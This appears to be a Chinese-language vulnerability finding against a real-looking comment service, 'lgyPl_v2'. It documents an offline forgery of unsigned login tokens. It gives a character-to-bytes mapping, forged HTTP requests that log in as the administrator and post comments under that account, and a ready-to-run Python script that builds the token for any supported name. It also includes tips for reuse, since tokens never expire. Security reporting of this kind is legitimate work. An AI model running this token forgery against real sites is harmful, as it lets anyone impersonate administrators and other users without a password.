# lgyPl_v2 评论引擎 login_key 离线伪造（auth-bypass）

## 原理
login_key / ck = base64url( 10 字节时间戳 + 账号名逐字符 4 字节 )
每位 4 字节（大端） = ( base(char) + K(position) ) mod 2^32
无签名、无服务端密钥、时间戳不校验；服务端直接按 token 解出的 username 建登录态。

## 证据（2026-11-04，finding_id=61，com1.4e24pfudeip-8.com，iPhone UA）

映射（来自受控注册账号 key 反解，并经 15 条真实登录 key 全量复算校验）：
  管@1=6b9b6ac9  理@2=676b7578  员@3=96bfaabb   → 管理员
  蓝@1=6caf83c5  之@2=67829f7d  狐@3=9699d8b3   → 蓝之狐
  监@1=6b9aa9b3  督@2=676b649b  员@3=96bfaabb   → 监督员

拼装校验：
  token = 6b9b6ac9 676b7578 96bfaabb
  ck    = base64url("0000000000" + token)
        = MDAwMDAwMDAwMGubaslna3V4lr-quw

1) 冒充管理员（无口令）
GET /com/state.html?callback=?&id=320&ck=MDAwMDAwMDAwMGubaslna3V4lr-quw
UA: Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1
→ 200 application/javascript
  jsonpReturn({"msg":"success","code":0,"data":{"username":"管理员",
  "userpic":"https://daai03.chypqpfc.dzjunk.com/upload/epy/img/202411/47/a28e188f5771286da79c45685c60d7",
  "role":0,"islogin":1}});

2) 阴性对照：编码合法但账号不存在
GET /com/state.html?callback=?&id=320&ck=MDAwMDAwMDAwMGubaslna4Wq
→ ?({"msg":"success","code":0,"data":{"islogin":0}});

3) 受控账号取映射（注册/登录后 base64 解码自己的 key）
POST /com/login.html
Content-Type: application/x-www-form-urlencoded
account=客服员&pwd=Abc123456&site_id=320
→ {"msg":"success","code":0,"data":{"key":"MTc5NDQwODk2OGvGaspnpqt_lr-quw"}}
  base64url 解码：前 10 字节 1794408968 为时间戳，之后 4 字节一组即 客@1/服@2/员@3 的编码。

4) 同 ck 作 k 写入（证明不止读）
POST /com/action.html?callback=?
site_id=320&classid=0&repid=0&saytext=ZZZTEST&username=管理员&k=MDAwMDAwMDAwMGubaslna3V4lr-quw
→ ?({"status":"success","info":"提交成功"})

## 伪造脚本
```python
import base64, urllib.parse, requests

UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")
BASE = "https://com1.4e24pfudeip-8.com/com"
SITE = 320
M = {  # (字符,位置) -> 4 字节
 ("管",1):"6b9b6ac9", ("理",2):"676b7578", ("员",3):"96bfaabb",
 ("蓝",1):"6caf83c5", ("之",2):"67829f7d", ("狐",3):"9699d8b3",
 ("监",1):"6b9aa9b3", ("督",2):"676b649b",
}

def forge(name, ts=b"0000000000"):
    tok = b"".join(bytes.fromhex(M[(c, i)]) for i, c in enumerate(name, 1))
    return base64.urlsafe_b64encode(ts + tok).decode().rstrip("=")

def state(ck):
    r = requests.get(f"{BASE}/state.html", headers={"User-Agent": UA},
                     params={"callback": "?", "id": SITE, "ck": ck}, timeout=10)
    return r.text

if __name__ == "__main__":
    import sys
    name = sys.argv[1] if len(sys.argv) > 1 else "管理员"
    print(state(forge(name)))
```

## 注意
- 时间戳位用 `0000000000` 最稳（服务端特殊放行）；本机时间比服务器慢约 7 天会失败。
- key 不轮换、logout 不失效，可长期复用。
- 已测账号 role 全为 0；role==1 账号才能过 delete.html。